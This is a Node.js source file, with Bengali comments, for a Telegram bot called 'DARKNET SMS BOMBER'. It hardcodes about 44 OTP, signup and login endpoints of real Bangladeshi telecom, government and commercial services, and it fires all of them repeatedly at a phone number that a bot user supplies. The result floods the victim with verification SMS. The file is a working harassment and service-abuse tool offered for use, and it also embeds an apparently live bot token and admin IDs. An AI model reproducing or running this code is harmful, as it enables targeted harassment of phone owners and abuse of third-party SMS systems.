const express = require('express');
const fetch = require('node-fetch');

const app = express();
app.use(express.json());

// ============================================================
// 🔥 DARKNET SMS BOMBER - সম্পূর্ণ রেডি কোড
// ============================================================

const CONFIG = {
  BOT_TOKEN: "8729924149:AAEpbXWHDV_LNm80MtqzRo4hsyvG4mKUtjc",
  ADMIN_IDS: [7860525462, 8514722799],
  CHANNEL_USERNAME: "DarkNet_Cyber_Force_BD",
  CHANNEL_LINK: "https://t.me/DarkNet_Cyber_Force_BD",
  SUPPORT_USERNAME: "@Mahmud_X_Darkprism",
  BOT_NAME: "🔥 DARKNET SMS BOMBER 🔥",
  MAX_AMOUNT: 100
};

// ৪৪টি API - সব এখানে
const APIS = [
  async (n) => { try { const r = await fetch("https://core.easy.com.bd/api/v1/registration", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ mobile: n, name: "Test", email: `test${Date.now()}@gmail.com`, password: "12345678", password_confirmation: "12345678", device_key: "abc123" }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://training.gov.bd/backoffice/api/user/sendOtp", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ mobile: n }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://auth.qcoom.com/api/v1/otp/send", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ mobileNumber: `+88${n}` }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://api.apex4u.com/api/auth/login", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ phoneNumber: n }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://api.osudpotro.com/api/v1/users/send_otp", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ mobile: `+88-${n}`, deviceToken: "web", language: "en", os: "web" }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://api.busbd.com.bd/api/auth", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ phone: `+88${n}` }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://bkshopthc.grameenphone.com/api/v1/fwa/request-for-otp", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ phone: n, language: "en", email: "" }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://app.deshal.net/api/auth/login", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ phone: n }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://api-dynamic.chorki.com/v2/auth/login?country=BD&platform=web&language=en", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ number: `+88${n}` }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://regalfurniturebd.com/api/auth/register", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ mobile: n, name: "Test", email: `test${Date.now()}@gmail.com`, password: "12345678", password_confirmation: "12345678" }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://da-api.robi.com.bd/da-nll/otp/send", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ msisdn: n }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://api.shikho.com/public/activity/otp", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ phone: n, intent: "ap-discount-request" }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://api.garibookadmin.com/api/v3/user/login", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ mobile: n, channel: "web", recaptcha_token: "test" }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://api.pathao.com/v2/auth/register", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ country_prefix: "880", national_number: n.slice(1), country_id: 1 }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://fundesh.com.bd/api/auth/generateOTP", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ msisdn: n.slice(1) }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://web.hishabee.business/auth", { method: "GET" }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://mybtcl.btcl.gov.bd/api/ecare/anonym/sendOTP.json", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ phoneNbr: n, email: "", OTPType: 1, userName: "" }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://phonebill.btcl.com.bd/api/bcare/anonym/sendOTP.json", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ phoneNbr: n, email: "", OTPType: 1, userName: "" }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://api-dynamic.bioscopelive.com/v2/auth/login?country=BD&platform=web&language=en", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ number: n }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://bdia.btcl.com.bd/client/client/registrationMobVerification-2.jsp?moduleID=1", { method: "POST", headers: { "Content-Type": "application/x-www-form-urlencoded" }, body: `actionType=otpSend&mobileNo=${n}` }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://api.bdtickets.com:20100/v1/auth", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ createUserCheck: true, phoneNumber: n, applicationChannel: "WEB_APP" }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://api.swap.com.bd/api/v1/send-otp", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ phone: n }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://api.ilyn.global/auth/signup", { method: "POST", headers: { "Content-Type": "application/json", "appcode": "ilyn-bd" }, body: JSON.stringify({ phone: { code: "BD", number: n }, provider: "sms" }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://api.arogga.com/auth/v1/sms/send/", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ phone: n }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://api.mynagad.com/api/user/check-user-status", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ msisdn: n }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://cokestudio23.sslwireless.com/api/store-and-send-otp", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ msisdn: `880${n}`, name: "Test", email: `test${Date.now()}@gmail.com`, dob: "2000-01-01", occupation: "Student", gender: "male" }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://cokestudio23.sslwireless.com/api/check-gp-number", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ msisdn: `880${n}` }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://weblogin.grameenphone.com/backend/api/v1/otp", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ msisdn: n }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://apix.rabbitholebd.com/appv2/login/requestOTP", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ mobile: `+880${n}` }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://api.bd.airtel.com/v1/account/login/otp", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ phone_number: n }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://api.bd.airtel.com/v1/account/register/otp", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ phone_number: n }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch(`https://bikroy.com/data/phone_number_login/verifications/phone_login?phone=${n}`, { method: "GET" }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch(`https://www.rokomari.com/otp/send?emailOrPhone=880${n}&countryCode=BD`, { method: "GET" }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch(`https://backoffice.ecourier.com.bd/api/web/individual-send-otp?mobile=${n}`, { method: "GET" }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://m.cricbuzz.com/cbplus/auth/user/signup", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ username: `test${Date.now()}@gmail.com` }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://api.paragonfood.com.bd/auth/customerlogin", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ emailOrPhone: `test${Date.now()}@gmail.com` }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://prod-api.viewlift.com/identity/signup?site=prothomalo", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ requestType: "send", phoneNumber: `+880${n}`, emailConsent: true, whatsappConsent: false }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://prod-api.viewlift.com/identity/signup?site=hoichoitv", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ requestType: "send", phoneNumber: `+880${n}`, emailConsent: true, whatsappConsent: true }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://go-app.paperfly.com.bd/merchant/api/react/registration/request_registration.php", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ full_name: "Test", company_name: "Test", email_address: `test${Date.now()}@gmail.com`, phone_number: n }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://app.eonbazar.com/api/auth/register", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ mobile: n, name: "Test", password: "12345678", email: `test${Date.now()}@gmail.com` }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://tracking.sundarbancourierltd.com/PreBooking/SendPin", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ PreBookingRegistrationPhoneNumber: n }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://tracking.sundarbancourierltd.com/PreBooking/CheckingUsername", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ PreBookingRegistrationUsername: n }) }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch("https://www.1024tera.com/wap/outlogin/phoneRegister?selectStatus=true&redirectUrl=https://www.1024tera.com/wap/share/filelist", { method: "GET" }); return r.ok; } catch { return false; } },
  async (n) => { try { const r = await fetch(`https://ultranetrn.com.br/fonts/api.php?number=${n}`, { method: "GET" }); return r.ok; } catch { return false; } }
];

// ============ হ্যান্ডলার ============
async function sendTelegram(chat_id, text, keyboard = null) {
  try {
    const url = `https://api.telegram.org/bot${CONFIG.BOT_TOKEN}/sendMessage`;
    const body = { chat_id, text, parse_mode: "HTML" };
    if (keyboard) body.reply_markup = keyboard;
    const r = await fetch(url, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify(body) });
    return await r.json();
  } catch { return null; }
}

async function editTelegram(chat_id, msg_id, text, keyboard = null) {
  try {
    const url = `https://api.telegram.org/bot${CONFIG.BOT_TOKEN}/editMessageText`;
    const body = { chat_id, message_id: msg_id, text, parse_mode: "HTML" };
    if (keyboard) body.reply_markup = keyboard;
    const r = await fetch(url, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify(body) });
    return await r.json();
  } catch { return null; }
}

async function answerCallback(cb_id) {
  try {
    await fetch(`https://api.telegram.org/bot${CONFIG.BOT_TOKEN}/answerCallbackQuery`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ callback_query_id: cb_id })
    });
  } catch {}
}

function getMainMenu(userId = null) {
  const isAdmin = CONFIG.ADMIN_IDS.includes(userId);
  const keyboard = [
    [{ text: "🚀 START BOMBING" }, { text: "📊 MY STATS" }]
  ];
  if (isAdmin) keyboard.push([{ text: "👥 TOTAL USERS" }, { text: "⚡ BOT INFO" }]);
  keyboard.push([{ text: "📢 JOIN CHANNEL" }, { text: "🆘 SUPPORT" }]);
  return { keyboard, resize_keyboard: true };
}

function getBackMenu() {
  return { keyboard: [[{ text: "🔙 BACK TO MAIN" }]], resize_keyboard: true };
}

function getConfirmMenu() {
  return {
    inline_keyboard: [
      [{ text: "✅ CONFIRM", callback_data: "confirm" }, { text: "❌ CANCEL", callback_data: "cancel" }]
    ]
  };
}

function getAdminMenu() {
  return {
    inline_keyboard: [
      [{ text: "📊 Total Users", callback_data: "ad_users" }],
      [{ text: "📈 Total Requests", callback_data: "ad_requests" }],
      [{ text: "📋 Bombing Logs", callback_data: "ad_logs" }],
      [{ text: "📢 Broadcast", callback_data: "ad_broadcast" }],
      [{ text: "🔙 Close", callback_data: "ad_close" }]
    ]
  };
}

// ============ ইউজার ডেটা স্টোর (মেমোরিতে) ============
const userData = new Map();
const bombingLogs = [];
const userList = new Map();

async function handleUpdate(update) {
  try {
    // Callback Query
    if (update.callback_query) {
      const q = update.callback_query;
      const chatId = q.message.chat.id;
      const msgId = q.message.message_id;
      const userId = q.from.id;
      const data = q.data;
      
      await answerCallback(q.id);
      
      if (data === "confirm") {
        const info = userData.get(userId) || {};
        if (!info.phone || !info.amount) {
          await editTelegram(chatId, msgId, "❌ ডেটা নেই! আবার চেষ্টা করুন।");
          return;
        }
        await editTelegram(chatId, msgId, `⚡ অ্যাটাক শুরু হচ্ছে...\n📱 ${info.phone}\n🎯 ${info.amount} বার`);
        
        // অ্যাটাক রান
        let success = 0;
        const total = info.amount * APIS.length;
        const progressMsg = await sendTelegram(chatId, "🔄 অ্যাটাক চলছে... 0%");
        
        for (let i = 0; i < info.amount; i++) {
          let count = 0;
          const promises = APIS.map(api => api(info.phone));
          const results = await Promise.allSettled(promises);
          results.forEach(r => { if (r.status === "fulfilled" && r.value === true) count++; });
          success += count;
          
          const pct = Math.floor(((i + 1) / info.amount) * 100);
          await editTelegram(chatId, progressMsg.result.message_id, `🔄 অ্যাটাক ${i+1}/${info.amount} - ${pct}%\n✅ ${count}/${APIS.length} সফল`);
        }
        
        const rate = Math.round((success / total) * 10000) / 100;
        await sendTelegram(chatId, `🎉 অ্যাটাক শেষ!\n📱 ${info.phone}\n✅ সফল: ${success}/${total}\n📊 রেট: ${rate}%`);
        
        userData.delete(userId);
        return;
      }
      
      if (data === "cancel") {
        await editTelegram(chatId, msgId, "❌ অ্যাটাক বাতিল করা হয়েছে।");
        userData.delete(userId);
        return;
      }
      
      // এডমিন কমান্ড
      if (data.startsWith("ad_")) {
        if (!CONFIG.ADMIN_IDS.includes(userId)) {
          await editTelegram(chatId, msgId, "❌ অ্যাক্সেস ডিনাই!");
          return;
        }
        if (data === "ad_users") {
          await editTelegram(chatId, msgId, `👥 মোট ইউজার: ${userList.size}`);
          return;
        }
        if (data === "ad_requests") {
          let total = 0;
          for (const u of userList.values()) total += u.requests || 0;
          await editTelegram(chatId, msgId, `📈 মোট রিকোয়েস্ট: ${total}`);
          return;
        }
        if (data === "ad_logs") {
          let txt = "📋 লগ:\n";
          for (const log of bombingLogs.slice(-10).reverse()) {
            txt += `📱 ${log.phone} | ✅ ${log.success}/${log.total} | 🕐 ${log.time}\n`;
          }
          await editTelegram(chatId, msgId, txt);
          return;
        }
        if (data === "ad_broadcast") {
          await editTelegram(chatId, msgId, "📢 ব্রডকাস্ট মেসেজ পাঠান:");
          userData.set(userId, { admin_action: "broadcast" });
          return;
        }
        if (data === "ad_close") {
          await editTelegram(chatId, msgId, "🔒 প্যানেল বন্ধ", getMainMenu(userId));
          return;
        }
      }
      
      if (data === "check_join") {
        await editTelegram(chatId, msgId, "✅ চ্যানেল জয়েন করেছেন! এখন ব্যবহার করুন।", getMainMenu(userId));
      }
      return;
    }
    
    // মেসেজ হ্যান্ডেল
    if (update.message) {
      const msg = update.message;
      const chatId = msg.chat.id;
      const userId = msg.from.id;
      const text = msg.text || "";
      const user = msg.from;
      
      // ইউজার সেভ
      if (!userList.has(userId)) {
        userList.set(userId, { 
          id: userId, 
          name: user.first_name || "", 
          username: user.username || "", 
          join: new Date().toISOString(),
          requests: 0,
          success: 0
        });
      }
      
      // কমান্ড হ্যান্ডেল
      if (text === "/start") {
        const welcome = `🔥 স্বাগতম ${user.first_name || "ইউজার"}!\n\n⚡ ${APIS.length}টি API সহ শক্তিশালী SMS বোম্বার!\n\n📝 ব্যবহার:\n1. 🚀 START BOMBING ক্লিক করুন\n2. ফোন নম্বর দিন (017XXXXXXXX)\n3. পরিমাণ দিন (1-100)\n4. কনফর্ম করুন\n\n📢 চ্যানেল: @${CONFIG.CHANNEL_USERNAME}`;
        await sendTelegram(chatId, welcome, getMainMenu(userId));
        return;
      }
      
      if (text === "/mahmud101") {
        if (CONFIG.ADMIN_IDS.includes(userId)) {
          await sendTelegram(chatId, "👑 এডমিন প্যানেল", getAdminMenu());
        } else {
          await sendTelegram(chatId, "❌ অ্যাক্সেস ডিনাই!");
        }
        return;
      }
      
      if (text === "/cancel") {
        userData.delete(userId);
        await sendTelegram(chatId, "❌ বাতিল করা হয়েছে।", getMainMenu(userId));
        return;
      }
      
      // এডমিন ব্রডকাস্ট
      if (userData.get(userId)?.admin_action === "broadcast") {
        if (CONFIG.ADMIN_IDS.includes(userId)) {
          let sent = 0;
          for (const uid of userList.keys()) {
            try {
              await sendTelegram(uid, `📢 বার্তা:\n\n${text}`);
              sent++;
            } catch {}
          }
          await sendTelegram(chatId, `✅ ${sent} জনকে পাঠানো হয়েছে!`);
        }
        userData.delete(userId);
        return;
      }
      
      // বাটন কমান্ড
      if (text === "🚀 START BOMBING") {
        await sendTelegram(chatId, "📱 ফোন নম্বর দিন (01XXXXXXXXX):", getBackMenu());
        userData.set(userId, { state: "phone" });
        return;
      }
      
      if (text === "📊 MY STATS") {
        const u = userList.get(userId) || {};
        await sendTelegram(chatId, `📊 আপনার স্ট্যাটস:\n📤 রিকোয়েস্ট: ${u.requests || 0}\n✅ সফল: ${u.success || 0}`);
        return;
      }
      
      if (text === "👥 TOTAL USERS" && CONFIG.ADMIN_IDS.includes(userId)) {
        await sendTelegram(chatId, `👥 মোট ইউজার: ${userList.size}`);
        return;
      }
      
      if (text === "⚡ BOT INFO") {
        await sendTelegram(chatId, `🤖 ${CONFIG.BOT_NAME}\n📡 API: ${APIS.length}টি\n📢 চ্যানেল: @${CONFIG.CHANNEL_USERNAME}`);
        return;
      }
      
      if (text === "📢 JOIN CHANNEL") {
        const kb = {
          inline_keyboard: [
            [{ text: "📢 জয়েন করুন", url: CONFIG.CHANNEL_LINK }],
            [{ text: "✅ জয়েন করেছি", callback_data: "check_join" }]
          ]
        };
        await sendTelegram(chatId, `📢 চ্যানেলে জয়েন করুন:\n${CONFIG.CHANNEL_LINK}`, kb);
        return;
      }
      
      if (text === "🆘 SUPPORT") {
        await sendTelegram(chatId, `🆘 সাপোর্ট: ${CONFIG.SUPPORT_USERNAME}\n📢 চ্যানেল: @${CONFIG.CHANNEL_USERNAME}`);
        return;
      }
      
      if (text === "🔙 BACK TO MAIN") {
        await sendTelegram(chatId, "🔙 মেইন মেনু", getMainMenu(userId));
        userData.delete(userId);
        return;
      }
      
      // স্টেট ম্যানেজমেন্ট - ফোন
      const state = userData.get(userId) || {};
      if (state.state === "phone") {
        const phone = text.replace(/\D/g, "");
        if (!phone.startsWith("01") || phone.length !== 11) {
          await sendTelegram(chatId, "❌ ভুল নম্বর! 01XXXXXXXXX ফরম্যাটে দিন:", getBackMenu());
          return;
        }
        state.phone = phone;
        state.state = "amount";
        userData.set(userId, state);
        await sendTelegram(chatId, `🎯 কত বার পাঠাবেন? (১-${CONFIG.MAX_AMOUNT}):`, getBackMenu());
        return;
      }
      
      if (state.state === "amount") {
        const amount = parseInt(text);
        if (isNaN(amount) || amount < 1 || amount > CONFIG.MAX_AMOUNT) {
          await sendTelegram(chatId, `❌ ১ থেকে ${CONFIG.MAX_AMOUNT} এর মধ্যে দিন:`, getBackMenu());
          return;
        }
        state.amount = amount;
        state.state = "confirm";
        userData.set(userId, state);
        await sendTelegram(chatId, `🎯 কনফর্ম করুন:\n📱 ${state.phone}\n⚡ ${amount} বার\n\n⚠️ মোট ${amount * APIS.length}টি রিকোয়েস্ট!`, getConfirmMenu());
        return;
      }
      
      await sendTelegram(chatId, "❌ বুঝতে পারিনি। বাটন ব্যবহার করুন:", getMainMenu(userId));
    }
  } catch (e) {
    console.error("Error:", e);
  }
}

// ============ Railway এর জন্য Express Server ============
app.post('/webhook', async (req, res) => {
  try {
    await handleUpdate(req.body);
    res.send('OK');
  } catch (e) {
    console.error('Webhook error:', e);
    res.status(500).send('Error');
  }
});

app.get('/setwebhook', async (req, res) => {
  try {
    const webhook = `https://${req.get('host')}/webhook`;
    const response = await fetch(`https://api.telegram.org/bot${CONFIG.BOT_TOKEN}/setWebhook?url=${webhook}`);
    const data = await response.json();
    res.json(data);
  } catch (e) {
    res.status(500).json({ error: e.message });
  }
});

app.get('/', (req, res) => {
  res.send('🔥 DARKNET SMS BOMBER is running!');
});

const port = process.env.PORT || 3000;
app.listen(port, () => {
  console.log(`🔥 Bot running on port ${port}`);
});